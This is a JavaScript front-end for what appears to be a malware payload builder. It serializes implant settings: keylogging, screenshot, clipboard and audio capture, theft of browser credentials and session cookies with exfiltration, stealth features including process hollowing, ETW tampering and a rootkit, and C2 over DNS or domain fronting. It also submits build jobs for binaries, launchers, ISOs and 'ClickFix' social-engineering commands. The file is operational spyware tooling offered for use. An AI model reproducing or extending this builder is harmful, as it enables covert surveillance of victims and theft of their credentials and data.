/* ============================================================
   Payload Builder — form serialization, preview, build jobs, history
   ============================================================ */

const $id = (id) => document.getElementById(id);
const val = (id, def = '') => {
    const el = $id(id);
    return el && el.value !== undefined ? String(el.value).trim() || def : def;
};
const checked = (id) => !!($id(id) && $id(id).checked);
const num = (id, def) => {
    const raw = val(id, '');
    if (raw === '') return def;
    const n = Number(raw);
    return Number.isFinite(n) ? n : def;
};

document.addEventListener('DOMContentLoaded', async () => {
    wireEvents();
    await loadDefaults();
    await Promise.all([loadTemplates(), loadEnrollmentKeys(), loadHistory()]);
    await applyDeployQueryPrefill();
    previewYaml().catch(() => {});
});

async function applyDeployQueryPrefill() {
    const params = new URLSearchParams(window.location.search);
    const presetId = params.get('preset');
    if (presetId) {
        const data = await apiFetch('/api/dashboard/presets');
        const presets = (data && data.presets) || [];
        const preset = presets.find(p => p.id === presetId);
        if (preset && preset.form) applyTemplate(preset.form);
        if (preset) showToast(`Loaded mission preset: ${preset.name}`, '', 'success');
    }
    const name = params.get('name');
    const target = params.get('target_os');
    const campaign = params.get('campaign');
    if (name && $id('plName')) $id('plName').value = name;
    if (target && $id('plTargetOs')) $id('plTargetOs').value = target;
    if (campaign && $id('plCampaign')) $id('plCampaign').value = campaign;
}

function wireEvents() {
    $id('previewYamlBtn').addEventListener('click', () => previewYaml().catch(() => {}));
    $id('generatePayloadBtn').addEventListener('click', () => generatePayload().catch(console.error));
    $id('copyYamlBtn').addEventListener('click', async () => {
        await copyToClipboard($id('payloadYamlPreview').textContent || '');
        showToast('YAML copied', '', 'success');
    });
    $id('copyClickfixBtn').addEventListener('click', async () => {
        await copyToClipboard($id('clickfixCommandPreview').textContent || '');
        showToast('ClickFix command copied', '', 'success');
    });
    $id('saveTemplateBtn').addEventListener('click', () => saveTemplate().catch(console.error));
    $id('refreshHistoryBtn').addEventListener('click', () => loadHistory().catch(console.error));
    $id('regenPayloadIdBtn').addEventListener('click', () => {
        $id('plPayloadId').value = genId();
    });
}

function genId() {
    if (window.crypto && crypto.randomUUID) return crypto.randomUUID().replace(/-/g, '');
    return Array.from({ length: 32 }, () => Math.floor(Math.random() * 16).toString(16)).join('');
}

async function loadDefaults() {
    const data = await apiFetch('/api/dashboard/payloads/defaults');
    if (!data) return;
    if (!val('plPayloadId')) $id('plPayloadId').value = data.payload_id || genId();
    if (!val('plListenerUrl')) $id('plListenerUrl').value = data.listener_url || '';
    if (!val('plServerKey')) $id('plServerKey').value = data.server_public_key || '';
    if (!val('fleetControllerUrl')) $id('fleetControllerUrl').value = data.controller_url || '';
    if (data.target_os) $id('plTargetOs').value = data.target_os;
    if (!data.server_public_key) {
        const warningsEl = $id('payloadWarnings');
        if (warningsEl) {
            warningsEl.style.display = 'flex';
            warningsEl.innerHTML = `<div class="warning-item">${escapeHtmlSafe(data.listener_hint || 'No server key yet — Deploy will generate one automatically.')}</div>`;
        }
    }
}

async function loadTemplates() {
    const container = $id('templateChips');
    const data = await apiFetch('/api/dashboard/payloads/templates');
    if (!container) return;
    const templates = (data && data.templates) || [];
    if (!templates.length) {
        container.innerHTML = '<span class="form-hint">No templates available</span>';
        return;
    }
    container.innerHTML = templates.map(t =>
        `<button type="button" class="chip" data-template="${escapeHtmlSafe(t.name)}" title="${escapeHtmlSafe(t.description || '')}">${escapeHtmlSafe(t.name)}</button>`
    ).join('');
    container.querySelectorAll('.chip').forEach(chip => {
        const tpl = templates.find(t => t.name === chip.dataset.template);
        chip.addEventListener('click', () => {
            if (!tpl) return;
            applyTemplate(tpl.form || {});
            container.querySelectorAll('.chip').forEach(c => c.classList.remove('active'));
            chip.classList.add('active');
            showToast(`Loaded template: ${tpl.name}`, '', 'success');
        });
    });
}

function applyTemplate(form) {
    if (!form || typeof form !== 'object') return;
    if (form.report_interval !== undefined) $id('plReportInterval').value = form.report_interval;
    if (form.stealth) {
        if (form.stealth.level) $id('stLevel').value = form.stealth.level;
        for (const [key, val2] of Object.entries(form.stealth)) {
            const el = $id(`st_${key}`);
            if (el && typeof val2 === 'boolean') el.checked = val2;
        }
    }
    if (form.captures && typeof form.captures === 'object') {
        for (const [name, cfg] of Object.entries(form.captures)) {
            const cb = $id(`cap_${name}`);
            if (cb && cfg && typeof cfg === 'object' && cfg.enabled !== undefined) cb.checked = !!cfg.enabled;
            if (name === 'screenshot' && cfg.quality !== undefined) $id('cap_screenshot_quality').value = cfg.quality;
            if (name === 'clipboard' && cfg.poll_interval !== undefined) $id('cap_clipboard_interval').value = cfg.poll_interval;
            if (name === 'window' && cfg.poll_interval !== undefined) $id('cap_window_interval').value = cfg.poll_interval;
        }
    }
    if (form.harvest) {
        if (form.harvest.enabled !== undefined) $id('hvEnabled').checked = !!form.harvest.enabled;
        if (form.harvest.interval_seconds !== undefined) $id('hvInterval').value = form.harvest.interval_seconds;
        if (form.harvest.change_detection !== undefined) $id('hvChangeDetection').checked = !!form.harvest.change_detection;
        if (form.harvest.exfil !== undefined) $id('hvExfil').checked = !!form.harvest.exfil;
        if (Array.isArray(form.harvest.sources)) {
            ['browser_creds', 'keys', 'browser_data', 'session_cookies'].forEach(s => {
                const el = $id(`hv_${s}`);
                if (el) el.checked = form.harvest.sources.includes(s);
            });
        }
    }
    if (form.recording) {
        if (form.recording.enabled !== undefined) $id('recEnabled').checked = !!form.recording.enabled;
        if (form.recording.auto_start !== undefined && $id('recAutoStart')) $id('recAutoStart').checked = !!form.recording.auto_start;
        if (form.recording.idle_screenshot_seconds !== undefined) $id('recIdle').value = form.recording.idle_screenshot_seconds;
        if (form.recording.screenshot_quality !== undefined) $id('recQuality').value = form.recording.screenshot_quality;
        if (form.recording.retention_days !== undefined) $id('recRetention').value = form.recording.retention_days;
    }
    if (form.fleet && form.fleet.enabled !== undefined && $id('fleetEnabled')) $id('fleetEnabled').checked = !!form.fleet.enabled;
    if (form.sync && form.sync.enabled !== undefined && $id('syncEnabled')) $id('syncEnabled').checked = !!form.sync.enabled;
    previewYaml().catch(() => {});
}

async function saveTemplate() {
    const name = val('templateNameInput');
    if (!name) {
        showToast('Template name required', '', 'warning');
        return;
    }
    try {
        await apiSend('/api/dashboard/payloads/templates', 'POST', {
            name,
            description: 'Saved from payload builder',
            form: buildForm(),
        });
        $id('templateNameInput').value = '';
        showToast('Template saved', name, 'success');
        await loadTemplates();
    } catch (e) {
        showToast('Save template failed', e.message || '', 'error');
    }
}

async function loadEnrollmentKeys() {
    const select = $id('fleetEnrollmentKey');
    if (!select) return;
    const data = await apiFetch('/api/dashboard/enrollment-keys');
    const keys = (data && data.keys) || [];
    const current = select.value;
    select.innerHTML = '<option value="">No enrollment key</option>' + keys.map(k => {
        const label = `${k.label || 'key'} (${String(k.key).slice(0, 8)}…)`;
        return `<option value="${escapeHtmlSafe(k.key)}">${escapeHtmlSafe(label)}</option>`;
    }).join('');
    if (current) select.value = current;
}

function buildForm() {
    const tags = val('plTags').split(',').map(s => s.trim()).filter(Boolean);
    const failover = val('plFailover').split(',').map(s => s.trim()).filter(Boolean);
    const sources = ['browser_creds', 'keys', 'browser_data', 'session_cookies'].filter(s => checked(`hv_${s}`));
    const forms = {
        name: val('plName'),
        campaign: val('plCampaign'),
        tags,
        target_os: val('plTargetOs', 'linux'),
        target_arch: val('plTargetArch'),
        payload_id: val('plPayloadId'),
        kill_date: val('plKillDate'),
        report_interval: num('plReportInterval', 30),
        build_level: val('plBuildLevel', 'standard'),
        listener_url: val('plListenerUrl'),
        server_public_key: val('plServerKey'),
        transport_method: val('plTransportMethod', 'http'),
        failover,
        captures: {
            keyboard: { enabled: checked('cap_keyboard') },
            mouse: { enabled: checked('cap_mouse') },
            screenshot: {
                enabled: checked('cap_screenshot'),
                quality: num('cap_screenshot_quality', 80),
            },
            clipboard: {
                enabled: checked('cap_clipboard'),
                poll_interval: num('cap_clipboard_interval', 5),
            },
            window: {
                enabled: checked('cap_window'),
                poll_interval: num('cap_window_interval', 2),
            },
            audio: { enabled: checked('cap_audio') },
        },
        stealth: {
            level: val('stLevel', 'off'),
            enabled: val('stLevel', 'off') !== 'off',
            process_mask: checked('st_process_mask'),
            fs_cloak: checked('st_fs_cloak'),
            log_control: checked('st_log_control'),
            detection_awareness: checked('st_detection_awareness'),
            network_normalizer: checked('st_network_normalizer'),
            memory_cloak: checked('st_memory_cloak'),
            image_scrubber: checked('st_image_scrubber'),
            env_sanitizer: checked('st_env_sanitizer'),
            crash_guard: checked('st_crash_guard'),
            hollowing: checked('st_hollowing'),
            etw: checked('st_etw'),
            rootkit: checked('st_rootkit'),
        },
        harvest: {
            enabled: checked('hvEnabled'),
            sources,
            interval_seconds: num('hvInterval', 3600),
            change_detection: checked('hvChangeDetection'),
            exfil: checked('hvExfil'),
        },
        recording: {
            enabled: checked('recEnabled'),
            idle_screenshot_seconds: num('recIdle', 5),
            screenshot_quality: num('recQuality', 70),
            auto_start: checked('recAutoStart'),
            retention_days: num('recRetention', 7),
        },
        fleet: {
            enabled: checked('fleetEnabled'),
            agent: {
                controller_url: val('fleetControllerUrl'),
                enrollment_key: val('fleetEnrollmentKey'),
            },
        },
        controller_url: val('fleetControllerUrl'),
        enrollment_key: val('fleetEnrollmentKey'),
        sync: {
            enabled: checked('syncEnabled'),
            mode: val('syncMode', 'immediate'),
            interval_seconds: num('syncInterval', 10),
            max_batch_size: num('syncBatch', 50),
            compression: checked('syncCompression'),
        },
        self_destruct: {
            secure_wipe: checked('sdSecureWipe'),
            remove_service: checked('sdRemoveService'),
            remove_program: checked('sdRemoveProgram'),
        },
        c2: {
            enabled: checked('c2Enabled'),
            method: val('c2Method', 'dns'),
            interval_seconds: num('c2Interval', 60),
            dns: {
                domain: val('c2DnsDomain'),
                nameserver: val('c2DnsNameserver'),
            },
            https_covert: { endpoint: val('c2HttpsEndpoint') },
            domain_fronting: {
                front_domain: val('c2DfFrontDomain'),
                real_host: val('c2DfRealHost'),
                path: val('c2DfPath', '/api/v1/analytics'),
            },
        },
    };
    return forms;
}

async function previewYaml() {
    const preview = $id('payloadYamlPreview');
    const warningsEl = $id('payloadWarnings');
    const hashEl = $id('payloadConfigHash');
    try {
        const data = await apiSend('/api/dashboard/payloads/preview', 'POST', { form: buildForm() });
        if (preview) preview.textContent = data.config_yaml || '';
        if (hashEl) hashEl.textContent = data.config_hash ? `sha256:${data.config_hash.slice(0, 12)}` : '';
        const warnings = data.warnings || [];
        if (warningsEl) {
            warningsEl.style.display = warnings.length ? 'flex' : 'none';
            warningsEl.innerHTML = warnings.map(w => `<div class="warning-item">${escapeHtmlSafe(w)}</div>`).join('');
        }
        const clickfixEl = $id('clickfixCommandPreview');
        if (clickfixEl) clickfixEl.textContent = data.clickfix_command || 'ClickFix command unavailable';
        return data;
    } catch (e) {
        if (preview) preview.textContent = `# Preview error\n# ${e.message || 'Invalid form'}`;
        if (warningsEl) {
            warningsEl.style.display = 'flex';
            warningsEl.innerHTML = `<div class="warning-item">${escapeHtmlSafe(e.message || 'Preview failed')}</div>`;
        }
        if (hashEl) hashEl.textContent = '';
        throw e;
    }
}

async function generatePayload() {
    const artifacts = ['config', 'script', 'binary', 'stub', 'launcher', 'clickfix', 'iso'].filter(k => checked(`art_${k}`));
    const hint = $id('generateHint');
    if (!artifacts.length) {
        showToast('Select at least one artifact', '', 'warning');
        return;
    }
    if (hint) hint.textContent = 'Queued...';
    const card = $id('jobStatusCard');
    const result = $id('jobResult');
    if (card) card.style.display = 'block';
    if (result) result.innerHTML = '';
    setProgress(5, 'Submitting build...');

    let jobId;
    try {
        const data = await apiSend('/api/dashboard/payloads/build', 'POST', {
            form: buildForm(),
            artifacts,
        });
        jobId = data.job_id;
    } catch (e) {
        if (hint) hint.textContent = e.message || 'Build failed';
        showToast('Build failed', e.message || '', 'error');
        return;
    }
    if (!jobId) return;

    try {
        for (let i = 0; i < 1800; i++) {
            const job = await apiFetch(`/api/dashboard/payloads/jobs/${encodeURIComponent(jobId)}`);
            if (!job) throw new Error('Job status unavailable');
            setProgress(job.progress || 0, job.status === 'running' ? 'Building artifacts...' : job.status);
            if (job.status === 'done' || job.status === 'error') {
                renderJobResult(job);
                if (job.status === 'done') {
                    showToast('Build complete', '', 'success');
                    if (hint) hint.textContent = 'Build complete';
                } else {
                    showToast('Build finished with error', job.error || '', 'error');
                    if (hint) hint.textContent = 'Error — sync artifacts still available';
                }
                loadHistory().catch(console.error);
                return;
            }
            await new Promise(r => setTimeout(r, 800));
        }
        showToast('Build still running', 'Check build history shortly.', 'warning');
    } catch (e) {
        showToast('Job polling failed', e.message || '', 'error');
    }
}

function setProgress(pct, text) {
    const fill = $id('jobProgressFill');
    const pctEl = $id('jobProgressPct');
    const textEl = $id('jobProgressText');
    if (fill) fill.style.width = `${Math.max(0, Math.min(100, pct))}%`;
    if (pctEl) pctEl.textContent = `${pct}%`;
    if (textEl) textEl.textContent = text || '';
}

function renderJobResult(job) {
    const container = $id('jobResult');
    if (!container) return;
    const res = job.result || null;
    const artifacts = (res && res.artifacts) || [];
    const ref = (res && (res.payload_id || res.id)) || '';
    if (!artifacts.length) {
        container.innerHTML = job.error ? `<div class="warning-item" style="margin-top:10px">${escapeHtmlSafe(job.error)}</div>` : '';
        return;
    }
    let html = '';
    if (job.error) html += `<div class="warning-item" style="margin-top:10px">${escapeHtmlSafe(job.error)}</div>`;
    html += '<div class="download-list">';
    for (const art of artifacts) {
        const kind = art.kind || 'artifact';
        const size = art.size ? `${Math.round(art.size / 1024)} KB` : '';
        html += `<a class="btn btn-sm btn-primary" href="/api/dashboard/payloads/${encodeURIComponent(ref)}/download/${encodeURIComponent(kind)}" target="_blank">Download ${escapeHtmlSafe(kind)}</a>`;
        html += `<span class="artifact-meta">${escapeHtmlSafe(size)}</span>`;
    }
    html += '</div>';
    container.innerHTML = html;
}

async function loadHistory() {
    const tbody = $id('payloadHistoryBody');
    const data = await apiFetch('/api/dashboard/payloads');
    if (!tbody) return;
    const payloads = (data && data.payloads) || [];
    if (!payloads.length) {
        tbody.innerHTML = '<tr><td colspan="5" class="empty-state-sm">No payloads built yet</td></tr>';
        return;
    }
    tbody.innerHTML = payloads.map(p => {
        const ref = p.payload_id || p.id;
        const arts = (p.artifacts || []).map(a => {
            const kind = a.kind || 'artifact';
            return `<a class="btn btn-sm" style="margin:2px" href="/api/dashboard/payloads/${encodeURIComponent(ref)}/download/${encodeURIComponent(kind)}" target="_blank">${escapeHtmlSafe(kind)}</a>`;
        }).join('');
        const created = p.created_at ? new Date(p.created_at * 1000).toLocaleDateString() : '--';
        return `
            <tr>
                <td>
                    <div style="font-weight:600;color:var(--text-primary)">${escapeHtmlSafe(p.name)}</div>
                    <div class="artifact-meta">${escapeHtmlSafe(String(ref).slice(0, 12))} · ${created}</div>
                </td>
                <td>${escapeHtmlSafe(p.target_os)}</td>
                <td><span class="badge">${escapeHtmlSafe(p.level)}</span></td>
                <td>${arts || '<span class="text-muted">—</span>'}</td>
                <td style="text-align:right">
                    <button class="btn btn-sm btn-danger" data-delete-payload="${escapeHtmlSafe(p.id)}">Delete</button>
                </td>
            </tr>`;
    }).join('');
    tbody.querySelectorAll('[data-delete-payload]').forEach(btn => btn.addEventListener('click', async () => {
        if (!confirm('Delete this payload and its artifacts?')) return;
        try {
            await apiSend(`/api/dashboard/payloads/${encodeURIComponent(btn.dataset.deletePayload)}`, 'DELETE');
            showToast('Payload deleted', '', 'success');
            await loadHistory();
        } catch (e) {
            showToast('Delete failed', e.message || '', 'error');
        }
    }));
}
